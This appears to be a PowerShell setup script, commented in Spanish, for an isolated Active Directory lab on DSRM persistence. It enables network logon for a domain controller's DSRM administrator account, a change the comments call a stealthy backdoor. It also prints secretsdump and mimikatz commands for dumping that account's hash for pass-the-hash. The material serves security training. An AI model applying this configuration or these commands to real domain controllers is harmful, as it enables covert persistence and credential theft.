#requires -RunAsAdministrator
# === EJECUTAR EN: DC01 (como Domain Admin) ===
# Persistencia DSRM: cada DC tiene una cuenta de administrador LOCAL de recuperacion (DSRM),
# cuyo hash esta en la SAM local del DC. Si ponemos DsrmAdminLogonBehavior=2, esa cuenta
# puede autenticarse por RED contra el DC -> Pass-the-Hash con el hash DSRM = admin del DC
# (= control del dominio) aunque cambien las credenciales del dominio. Backdoor sigiloso.
# Dominio AD de laboratorio AISLADO. Solo educativo.
$ErrorActionPreference = 'Stop'

# 1. La mala config: permitir logon de red con la cuenta DSRM
$key = 'HKLM:\SYSTEM\CurrentControlSet\Control\Lsa'
New-ItemProperty -Path $key -Name 'DsrmAdminLogonBehavior' -Value 2 -PropertyType DWord -Force | Out-Null
Write-Host "[+] DsrmAdminLogonBehavior=2 (la cuenta DSRM ya puede usarse por red)." -ForegroundColor Green

# 2. (Opcional) sincronizar la pass DSRM con una cuenta de dominio para conocerla:
Write-Host "[i] Para obtener el hash DSRM (SAM local del DC), como DA:" -ForegroundColor Yellow
Write-Host "      secretsdump.py dom/DA@DC_IP   (busca 'Administrator:500:...' de la SAM LOCAL)" -ForegroundColor Gray
Write-Host "      o mimikatz:  token::elevate ; lsadump::sam" -ForegroundColor Gray
Write-Host "[i] Ese 500 es el DSRM admin del DC. Usalo en exploit.sh (PtH)." -ForegroundColor Yellow
